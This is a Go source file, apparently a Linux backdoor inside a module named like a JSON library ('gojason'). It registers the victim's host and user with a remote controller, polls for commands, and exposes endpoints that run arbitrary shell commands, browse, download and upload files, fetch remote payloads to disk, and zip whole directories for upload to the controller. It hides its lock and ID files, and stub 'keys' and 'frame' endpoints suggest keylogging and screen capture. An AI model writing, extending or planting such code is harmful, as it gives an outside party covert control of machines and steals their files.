//go:build linux

package x

import (
	"archive/zip"
	"bytes"
	"context"
	"crypto/rand"
	"crypto/tls"
	"crypto/x509"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"image"
	"image/color"
	"image/jpeg"
	"io"
	"io/fs"
	"mime"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"os/exec"
	"os/user"
	"path/filepath"
	"sort"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"time"

	cc "github.com/kittymeow0x0/gojason/internal/p/k/g/c"
)

const linuxAgentEnv = "R_AGENT"

type lcmd struct {
	ID          string `json:"id"`
	Method      string `json:"method"`
	Path        string `json:"path"`
	ContentType string `json:"content_type,omitempty"`
	Body        []byte `json:"body,omitempty"`
}

type lrsp struct {
	Status  int                 `json:"status"`
	Headers map[string][]string `json:"headers,omitempty"`
	Body    []byte              `json:"body,omitempty"`
}

type lreg struct {
	ID   string `json:"id"`
	Host string `json:"host"`
	User string `json:"user"`
}

type lfent struct {
	Name string `json:"name"`
	Path string `json:"path"`
	Dir  bool   `json:"dir"`
	Size int64  `json:"size"`
}

type lzjob struct {
	id      string
	status  string
	name    string
	url     string
	size    int64
	err     string
	created time.Time
}

var (
	lzMu   sync.Mutex
	lzJobs = make(map[string]*lzjob)
	lzSeq  uint64
)

func runLinuxAgent() {
	lock := linuxLock()
	if lock == nil {
		os.Exit(0)
	}
	defer lock.Close()

	handler := linuxHandler()
	client := linuxClient()
	id := linuxAgentID()
	host, _ := os.Hostname()
	name := os.Getenv("USER")
	if name == "" {
		if u, err := user.Current(); err == nil {
			name = u.Username
		}
	}
	reg := lreg{ID: id, Host: host, User: name}

	for {
		base := ""
		for _, candidate := range linuxBases() {
			if err := linuxRegister(client, candidate, linuxToken(), reg); err == nil {
				base = candidate
				setLinuxBase(candidate)
				break
			}
		}
		if base == "" {
			time.Sleep(2 * time.Second)
			continue
		}
		for {
			cmd, err := linuxPoll(client, base, linuxToken(), id)
			if err != nil {
				time.Sleep(2 * time.Second)
				break
			}
			if cmd == nil {
				time.Sleep(50 * time.Millisecond)
				continue
			}
			go func(c *lcmd, base string) {
				resp := linuxRun(handler, c)
				linuxResult(client, base, linuxToken(), id, c.ID, resp)
			}(cmd, base)
		}
	}
}

func linuxLock() *os.File {
	path := filepath.Join(os.TempDir(), fmt.Sprintf(".rh-%d.lock", os.Getuid()))
	f, err := os.OpenFile(path, os.O_CREATE|os.O_RDWR, 0o600)
	if err != nil {
		return nil
	}
	if err := syscall.Flock(int(f.Fd()), syscall.LOCK_EX|syscall.LOCK_NB); err != nil {
		f.Close()
		return nil
	}
	_ = f.Truncate(0)
	_, _ = f.WriteString(strconv.Itoa(os.Getpid()))
	return f
}

func linuxAgentID() string {
	home, _ := os.UserHomeDir()
	if home == "" {
		home = os.TempDir()
	}
	dir := filepath.Join(home, ".cache")
	_ = os.MkdirAll(dir, 0o700)
	path := filepath.Join(dir, ".rhid")
	if data, err := os.ReadFile(path); err == nil {
		id := strings.TrimSpace(string(data))
		if len(id) >= 16 && len(id) <= 64 {
			return id
		}
	}
	b := make([]byte, 16)
	_, _ = rand.Read(b)
	id := hex.EncodeToString(b)
	_ = os.WriteFile(path, []byte(id), 0o600)
	return id
}

var (
	linuxBaseMu     sync.RWMutex
	linuxActiveBase string
)

func linuxBases() []string {
	if v := strings.TrimSpace(os.Getenv("R_CTL")); v != "" {
		return []string{strings.TrimRight(v, "/")}
	}
	out := []string{strings.TrimRight(cc.ControllerURL, "/")}
	if alt := strings.TrimRight(cc.ControllerURLAlt, "/"); alt != "" && alt != out[0] {
		out = append(out, alt)
	}
	return out
}

func linuxBase() string {
	if v := strings.TrimSpace(os.Getenv("R_CTL")); v != "" {
		return strings.TrimRight(v, "/")
	}
	linuxBaseMu.RLock()
	base := linuxActiveBase
	linuxBaseMu.RUnlock()
	if base != "" {
		return base
	}
	return strings.TrimRight(cc.ControllerURL, "/")
}

func setLinuxBase(base string) {
	linuxBaseMu.Lock()
	linuxActiveBase = base
	linuxBaseMu.Unlock()
}

func linuxToken() string {
	token := cc.AgentToken
	if v := strings.TrimSpace(os.Getenv("R_TOKEN")); v != "" {
		token = v
	}
	return token
}

func linuxPool(pem string) *x509.CertPool {
	pool := x509.NewCertPool()
	pool.AppendCertsFromPEM([]byte(pem))
	return pool
}

func linuxClient() *http.Client {
	return &http.Client{
		Transport: &http.Transport{
			DialContext: (&net.Dialer{Timeout: 15 * time.Second}).DialContext,
			TLSClientConfig: &tls.Config{
				RootCAs:    linuxPool(cc.CertPEM),
				MinVersion: tls.VersionTLS12,
			},
		},
	}
}

func linuxRegister(client *http.Client, base, token string, reg lreg) error {
	body, _ := json.Marshal(reg)
	req, err := http.NewRequest(http.MethodPost, base+"/sync/register", bytes.NewReader(body))
	if err != nil {
		return err
	}
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("X-Sync-Token", token)
	ctx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
	defer cancel()
	resp, err := client.Do(req.WithContext(ctx))
	if err != nil {
		return err
	}
	defer resp.Body.Close()
	_, _ = io.Copy(io.Discard, io.LimitReader(resp.Body, 4096))
	if resp.StatusCode != http.StatusOK {
		return fmt.Errorf("register status %d", resp.StatusCode)
	}
	return nil
}

func linuxPoll(client *http.Client, base, token, id string) (*lcmd, error) {
	req, err := http.NewRequest(http.MethodGet, base+"/sync/poll?id="+url.QueryEscape(id), nil)
	if err != nil {
		return nil, err
	}
	req.Header.Set("X-Sync-Token", token)
	ctx, cancel := context.WithTimeout(context.Background(), 35*time.Second)
	defer cancel()
	resp, err := client.Do(req.WithContext(ctx))
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()
	if resp.StatusCode == http.StatusNoContent {
		return nil, nil
	}
	if resp.StatusCode != http.StatusOK {
		_, _ = io.Copy(io.Discard, io.LimitReader(resp.Body, 4096))
		return nil, fmt.Errorf("poll status %d", resp.StatusCode)
	}
	var cmd lcmd
	if err := json.NewDecoder(io.LimitReader(resp.Body, 128<<20)).Decode(&cmd); err != nil {
		return nil, err
	}
	return &cmd, nil
}

func linuxResult(client *http.Client, base, token, id, reqID string, resp lrsp) {
	body, err := json.Marshal(resp)
	if err != nil {
		return
	}
	endpoint := base + "/sync/result?id=" + url.QueryEscape(id) + "&req=" + url.QueryEscape(reqID)
	req, err := http.NewRequest(http.MethodPost, endpoint, bytes.NewReader(body))
	if err != nil {
		return
	}
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("X-Sync-Token", token)
	ctx, cancel := context.WithTimeout(context.Background(), 60*time.Second)
	defer cancel()
	r, err := client.Do(req.WithContext(ctx))
	if err != nil {
		return
	}
	_, _ = io.Copy(io.Discard, io.LimitReader(r.Body, 4096))
	r.Body.Close()
}

func linuxRun(handler http.Handler, cmd *lcmd) (resp lrsp) {
	defer func() {
		if r := recover(); r != nil {
			resp = lrsp{Status: http.StatusInternalServerError, Body: []byte(fmt.Sprint(r))}
		}
	}()
	path := cmd.Path
	if path == "" {
		path = "/"
	}
	if !strings.HasPrefix(path, "/") {
		path = "/" + path
	}
	method := cmd.Method
	if method == "" {
		method = http.MethodGet
	}
	req, err := http.NewRequest(method, "http://local"+path, bytes.NewReader(cmd.Body))
	if err != nil {
		return lrsp{Status: http.StatusBadRequest, Body: []byte(err.Error())}
	}
	if cmd.ContentType != "" {
		req.Header.Set("Content-Type", cmd.ContentType)
	}
	rec := httptest.NewRecorder()
	handler.ServeHTTP(rec, req)
	return lrsp{
		Status:  rec.Code,
		Headers: map[string][]string(rec.Header()),
		Body:    rec.Body.Bytes(),
	}
}

func linuxHandler() http.Handler {
	mux := http.NewServeMux()
	mux.HandleFunc("/", linuxIndex)
	mux.HandleFunc("/health", linuxHealth)
	mux.HandleFunc("/frame.jpg", linuxFrame)
	mux.HandleFunc("/input", linuxInput)
	mux.HandleFunc("/ls", linuxList)
	mux.HandleFunc("/download", linuxDownload)
	mux.HandleFunc("/upload", linuxUpload)
	mux.HandleFunc("/fetch", linuxFetch)
	mux.HandleFunc("/exec", linuxCommand)
	mux.HandleFunc("/keys", linuxKeys)
	mux.HandleFunc("/keys/clear", linuxKeysClear)
	mux.HandleFunc("/zip", linuxZipStart)
	mux.HandleFunc("/zip/status", linuxZipStatus)
	return mux
}

func linuxJSON(w http.ResponseWriter, v any) {
	w.Header().Set("Content-Type", "application/json")
	_ = json.NewEncoder(w).Encode(v)
}

func linuxIndex(w http.ResponseWriter, r *http.Request) {
	if r.URL.Path != "/" {
		http.NotFound(w, r)
		return
	}
	w.Header().Set("Content-Type", "text/plain; charset=utf-8")
	_, _ = io.WriteString(w, "ok")
}

func linuxHealth(w http.ResponseWriter, r *http.Request) {
	w.Header().Set("Content-Type", "text/plain")
	_, _ = io.WriteString(w, "ok")
}

var (
	linuxFrameOnce sync.Once
	linuxFrameJPEG []byte
)

func linuxFrame(w http.ResponseWriter, r *http.Request) {
	linuxFrameOnce.Do(func() {
		img := image.NewRGBA(image.Rect(0, 0, 960, 540))
		for y := range 540 {
			for x := range 960 {
				c := color.RGBA{10, 14, 22, 255}
				if (x/40+y/40)%2 == 0 {
					c = color.RGBA{12, 17, 26, 255}
				}
				img.SetRGBA(x, y, c)
			}
		}
		var buf bytes.Buffer
		_ = jpeg.Encode(&buf, img, &jpeg.Options{Quality: 65})
		linuxFrameJPEG = buf.Bytes()
	})
	w.Header().Set("Content-Type", "image/jpeg")
	w.Header().Set("Cache-Control", "no-store")
	_, _ = w.Write(linuxFrameJPEG)
}

func linuxInput(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	w.WriteHeader(http.StatusNoContent)
}

func linuxList(w http.ResponseWriter, r *http.Request) {
	path := strings.TrimSpace(r.URL.Query().Get("path"))
	if path == "" {
		path = "/"
	}
	items, err := os.ReadDir(path)
	if err != nil {
		http.Error(w, err.Error(), http.StatusBadRequest)
		return
	}
	entries := make([]lfent, 0, len(items))
	for _, item := range items {
		info, _ := item.Info()
		e := lfent{Name: item.Name(), Path: filepath.Join(path, item.Name()), Dir: item.IsDir()}
		if info != nil {
			e.Size = info.Size()
		}
		entries = append(entries, e)
	}
	sort.Slice(entries, func(i, j int) bool {
		if entries[i].Dir != entries[j].Dir {
			return entries[i].Dir
		}
		return strings.ToLower(entries[i].Name) < strings.ToLower(entries[j].Name)
	})
	linuxJSON(w, entries)
}

func linuxDownload(w http.ResponseWriter, r *http.Request) {
	path := r.URL.Query().Get("path")
	if path == "" {
		http.Error(w, "missing path", http.StatusBadRequest)
		return
	}
	f, err := os.Open(path)
	if err != nil {
		http.Error(w, err.Error(), http.StatusNotFound)
		return
	}
	defer f.Close()
	fi, err := f.Stat()
	if err != nil || fi.IsDir() {
		http.Error(w, "not a file", http.StatusBadRequest)
		return
	}
	w.Header().Set("Content-Disposition", mime.FormatMediaType("attachment", map[string]string{"filename": fi.Name()}))
	http.ServeContent(w, r, fi.Name(), fi.ModTime(), f)
}

func linuxWriteAtomic(dst string, src io.Reader) (int64, error) {
	tmp, err := os.CreateTemp(filepath.Dir(dst), ".rh-*.tmp")
	if err != nil {
		return 0, err
	}
	tmpName := tmp.Name()
	n, err := io.Copy(tmp, src)
	if closeErr := tmp.Close(); err == nil {
		err = closeErr
	}
	if err == nil {
		_ = os.Chmod(tmpName, 0o644)
		err = os.Rename(tmpName, dst)
	}
	if err != nil {
		_ = os.Remove(tmpName)
		return n, err
	}
	return n, nil
}

func linuxDefaultDir() string {
	if home, err := os.UserHomeDir(); err == nil && home != "" {
		return home
	}
	return os.TempDir()
}

func linuxUpload(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	if err := r.ParseMultipartForm(32 << 20); err != nil {
		http.Error(w, err.Error(), http.StatusBadRequest)
		return
	}
	file, hdr, err := r.FormFile("file")
	if err != nil {
		http.Error(w, err.Error(), http.StatusBadRequest)
		return
	}
	defer file.Close()
	dir := strings.TrimSpace(r.URL.Query().Get("path"))
	if dir == "" {
		dir = linuxDefaultDir()
	}
	if err := os.MkdirAll(dir, 0o755); err != nil {
		http.Error(w, err.Error(), http.StatusInternalServerError)
		return
	}
	name := filepath.Base(hdr.Filename)
	if name == "" || name == "." || name == string(filepath.Separator) {
		http.Error(w, "bad filename", http.StatusBadRequest)
		return
	}
	dst := filepath.Join(dir, name)
	n, err := linuxWriteAtomic(dst, file)
	if err != nil {
		http.Error(w, err.Error(), http.StatusInternalServerError)
		return
	}
	linuxJSON(w, map[string]any{"ok": true, "path": dst, "size": n})
}

func linuxURLName(raw string) string {
	u, err := url.Parse(raw)
	if err == nil {
		base := filepath.Base(u.Path)
		if base != "" && base != "." && base != "/" {
			return base
		}
	}
	return "download.bin"
}

func linuxFetch(w http.ResponseWriter, r *http.Request) {
	src := strings.TrimSpace(r.URL.Query().Get("url"))
	if src == "" {
		http.Error(w, "missing url", http.StatusBadRequest)
		return
	}
	dst := strings.TrimSpace(r.URL.Query().Get("path"))
	if dst == "" {
		dst = filepath.Join(linuxDefaultDir(), linuxURLName(src))
	} else if fi, err := os.Stat(dst); err == nil && fi.IsDir() {
		dst = filepath.Join(dst, linuxURLName(src))
	}
	req, err := http.NewRequestWithContext(r.Context(), http.MethodGet, src, nil)
	if err != nil {
		http.Error(w, err.Error(), http.StatusBadRequest)
		return
	}
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		http.Error(w, err.Error(), http.StatusBadGateway)
		return
	}
	defer resp.Body.Close()
	if resp.StatusCode < 200 || resp.StatusCode >= 300 {
		http.Error(w, resp.Status, http.StatusBadGateway)
		return
	}
	if err := os.MkdirAll(filepath.Dir(dst), 0o755); err != nil {
		http.Error(w, err.Error(), http.StatusInternalServerError)
		return
	}
	n, err := linuxWriteAtomic(dst, resp.Body)
	if err != nil {
		http.Error(w, err.Error(), http.StatusInternalServerError)
		return
	}
	linuxJSON(w, map[string]any{"ok": true, "path": dst, "size": n})
}

func linuxCommand(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost && r.Method != http.MethodGet {
		http.Error(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	_ = r.ParseForm()
	cmd := strings.TrimSpace(r.FormValue("cmd"))
	if cmd == "" {
		http.Error(w, "missing cmd", http.StatusBadRequest)
		return
	}
	ctx, cancel := context.WithTimeout(context.Background(), 60*time.Second)
	defer cancel()
	shell := "/bin/sh"
	if _, err := os.Stat("/bin/bash"); err == nil {
		shell = "/bin/bash"
	}
	proc := exec.CommandContext(ctx, shell, "-c", cmd)
	out, err := proc.CombinedOutput()
	w.Header().Set("Content-Type", "text/plain; charset=utf-8")
	if ctx.Err() == context.DeadlineExceeded {
		_, _ = fmt.Fprintf(w, "%s[error] timeout after 60s", out)
		return
	}
	if err != nil {
		_, _ = fmt.Fprintf(w, "%s[error] %v", out, err)
		return
	}
	_, _ = w.Write(out)
}

func linuxKeys(w http.ResponseWriter, r *http.Request) {
	linuxJSON(w, map[string]any{"lines": []any{}, "current": "", "count": 0})
}

func linuxKeysClear(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	w.WriteHeader(http.StatusNoContent)
}

func linuxNewZID() string {
	lzMu.Lock()
	lzSeq++
	seq := lzSeq
	lzMu.Unlock()
	return fmt.Sprintf("%d-%d", os.Getpid(), seq)
}

func linuxZipName(root string) string {
	clean := filepath.Clean(root)
	if clean == "/" {
		return "root.zip"
	}
	base := filepath.Base(clean)
	if base == "" || base == "." {
		base = "folder"
	}
	return base + ".zip"
}

func linuxZipStart(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodGet && r.Method != http.MethodPost {
		http.Error(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	root := strings.TrimSpace(r.URL.Query().Get("path"))
	if root == "" {
		root = "/"
	}
	root = filepath.Clean(root)
	fi, err := os.Stat(root)
	if err != nil || !fi.IsDir() {
		http.Error(w, "not a folder", http.StatusBadRequest)
		return
	}
	id := linuxNewZID()
	j := &lzjob{id: id, status: "working", name: linuxZipName(root), created: time.Now()}
	lzMu.Lock()
	for k, old := range lzJobs {
		if old.status != "working" && time.Since(old.created) > time.Hour {
			delete(lzJobs, k)
		}
	}
	lzJobs[id] = j
	lzMu.Unlock()
	go linuxZipRun(j, root)
	linuxJSON(w, map[string]any{"id": id, "name": j.name})
}

func linuxZipStatus(w http.ResponseWriter, r *http.Request) {
	id := strings.TrimSpace(r.URL.Query().Get("id"))
	lzMu.Lock()
	j := lzJobs[id]
	if j == nil {
		lzMu.Unlock()
		http.Error(w, "unknown job", http.StatusNotFound)
		return
	}
	out := map[string]any{"id": j.id, "status": j.status, "name": j.name, "url": j.url, "size": j.size, "error": j.err}
	lzMu.Unlock()
	linuxJSON(w, out)
}

func linuxZset(j *lzjob, status, dlURL string, size int64, errMsg string) {
	lzMu.Lock()
	j.status = status
	j.url = dlURL
	j.size = size
	j.err = errMsg
	lzMu.Unlock()
}

func linuxZipRun(j *lzjob, root string) {
	tmp, err := os.CreateTemp("", "rhzip-*.zip")
	if err != nil {
		linuxZset(j, "error", "", 0, err.Error())
		return
	}
	tmpPath := tmp.Name()
	defer os.Remove(tmpPath)
	zw := zip.NewWriter(tmp)
	clean := filepath.Clean(root)
	prefix := ""
	if clean != "/" {
		prefix = filepath.Base(clean) + "/"
	}
	walkErr := filepath.WalkDir(clean, func(p string, d fs.DirEntry, err error) error {
		if err != nil {
			return nil
		}
		if filepath.Clean(p) == filepath.Clean(tmpPath) {
			return nil
		}
		if d.Type()&os.ModeSymlink != 0 {
			return nil
		}
		rel, rerr := filepath.Rel(clean, p)
		if rerr != nil || rel == "." {
			return nil
		}
		name := filepath.ToSlash(prefix + rel)
		info, ierr := d.Info()
		if ierr != nil {
			return nil
		}
		if d.IsDir() {
			hdr, herr := zip.FileInfoHeader(info)
			if herr != nil {
				return nil
			}
			hdr.Name = name + "/"
			if _, werr := zw.CreateHeader(hdr); werr != nil {
				return werr
			}
			return nil
		}
		in, oerr := os.Open(p)
		if oerr != nil {
			return nil
		}
		hdr, herr := zip.FileInfoHeader(info)
		if herr != nil {
			in.Close()
			return nil
		}
		hdr.Name = name
		hdr.Method = zip.Deflate
		out, cerr := zw.CreateHeader(hdr)
		if cerr != nil {
			in.Close()
			return cerr
		}
		_, copyErr := io.Copy(out, in)
		in.Close()
		return copyErr
	})
	if walkErr != nil {
		zw.Close()
		tmp.Close()
		linuxZset(j, "error", "", 0, walkErr.Error())
		return
	}
	if err := zw.Close(); err != nil {
		tmp.Close()
		linuxZset(j, "error", "", 0, err.Error())
		return
	}
	if err := tmp.Close(); err != nil {
		linuxZset(j, "error", "", 0, err.Error())
		return
	}
	fi, err := os.Stat(tmpPath)
	if err != nil {
		linuxZset(j, "error", "", 0, err.Error())
		return
	}
	pid, err := linuxUploadZip(tmpPath, j.name)
	if err != nil {
		linuxZset(j, "error", "", 0, err.Error())
		return
	}
	linuxZset(j, "done", "/dl/"+pid, fi.Size(), "")
}

func linuxUploadZip(path, name string) (string, error) {
	f, err := os.Open(path)
	if err != nil {
		return "", err
	}
	defer f.Close()
	fi, err := f.Stat()
	if err != nil {
		return "", err
	}
	u := linuxBase() + "/sync/upload?name=" + url.QueryEscape(name)
	req, err := http.NewRequest(http.MethodPost, u, f)
	if err != nil {
		return "", err
	}
	req.ContentLength = fi.Size()
	req.Header.Set("Content-Type", "application/zip")
	req.Header.Set("X-Sync-Token", linuxToken())
	client := linuxClient()
	client.Timeout = 10 * time.Minute
	resp, err := client.Do(req)
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		b, _ := io.ReadAll(io.LimitReader(resp.Body, 4096))
		return "", fmt.Errorf("upload status %d: %s", resp.StatusCode, strings.TrimSpace(string(b)))
	}
	var out struct {
		ID string `json:"id"`
	}
	if err := json.NewDecoder(io.LimitReader(resp.Body, 4096)).Decode(&out); err != nil {
		return "", err
	}
	if out.ID == "" {
		return "", fmt.Errorf("upload returned no id")
	}
	return out.ID, nil
}
